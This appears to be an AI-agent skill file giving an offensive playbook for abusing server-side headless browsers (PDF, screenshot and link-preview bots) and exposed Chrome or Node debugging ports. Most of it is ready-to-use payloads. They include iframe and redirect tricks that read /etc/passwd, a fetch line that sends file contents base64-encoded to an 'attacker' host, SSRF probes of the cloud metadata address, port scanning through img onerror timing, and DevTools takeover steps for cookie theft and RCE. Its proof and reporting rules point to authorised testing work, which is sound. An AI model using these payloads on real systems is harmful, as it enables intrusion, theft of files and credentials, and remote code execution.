---
name: headless-browser
description: "Headless browser abuse. Use when a server renders attacker-controlled URLs/HTML (PDF/screenshot/preview bots) or exposes a Chrome/Node remote-debugging port."
metadata:
  user-invocable: "true"
---

# Headless Browser

## Shortcut
If a server-side headless browser renders your URL/HTML (PDF/screenshot/link-preview), try local file read via `file://`/iframe redirect, and SSRF/port-scan to internal services. If a remote-debugging port (Chrome 9222, Node `--inspect` 9229) is reachable, connect to the DevTools WebSocket for cookies, LFI, and RCE.

## Detection
- Print the address first: `<script>document.write(document.location+' '+48211*7)</script>`. `file://`: try files. `http(s)://` or `about:blank`: Chrome shows an empty frame for `file://`, go for ssrf.
- No sum in the PDF: JavaScript is off. `<img>`, `<link>`, `<iframe>` and CSS `url()` still fetch.
- The PDF names its maker: `pdfinfo x.pdf` or `strings x.pdf | grep -i producer` (then cve-exploits).
- Submit a page with `<iframe src="file:///etc/passwd">` or `window.location="file:///etc/passwd"`; check the rendered PDF/screenshot.
- Point the bot at `http://169.254.169.254/` or your Collaborator to confirm server-side fetch (SSRF).
- Expose check: `curl http://target:9222/json/version` returns a `webSocketDebuggerUrl` -> open debug port.

## Payloads
Local file read via rendered page:
```html
<iframe src="file:///etc/passwd" width=800 height=800></iframe>
<script>window.location="file:///etc/passwd"</script>
```
Exfil when `--allow-file-access`/`--disable-web-security`:
```html
<script>fetch("file:///etc/passwd").then(r=>r.text()).then(f=>fetch("//attacker/?d="+btoa(f)))</script>
```
Remote debugging takeover:
```
curl http://target:9222/json/version          # grab webSocketDebuggerUrl
# connect to ws:// -> run Runtime.evaluate, read cookies, Page.navigate to file://
node --inspect=0.0.0.0:9229 app.js            # exposed inspector = RCE
```

## Bypasses
- Blocked schemes: try `file:`, `jar:`, `view-source:`, redirect chains.
- SSRF port scan: inject `<img src=http://127.0.0.1:PORT>` and time onerror.

## Escalation & Impact
- LFI of server files (secrets, source), SSRF to cloud metadata/internal apps, and via the debug port: cookie theft, arbitrary file read, and RCE (Node inspector).

## Proof
- `/etc/hostname` or one harmless internal page in the PDF or picture, or a callback from the server's address. At a debug port: `/json/version` is enough; no cookies, no commands.

## Do not report
- Your own browser showing it, or a link preview that only fetches public pages.
- A call to your host alone, when fetching addresses is what the feature is for.

## Tools
- [WhiteChocolateMacademiaNut](https://github.com/slyd0g/WhiteChocolateMacademiaNut) (debug-port cookies/tabs), Collaborator/interactsh, `chrome://inspect`.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Headless%20Browser
- https://book.hacktricks.xyz/linux-hardening/privilege-escalation/electron-cef-chromium-debugger-abuse
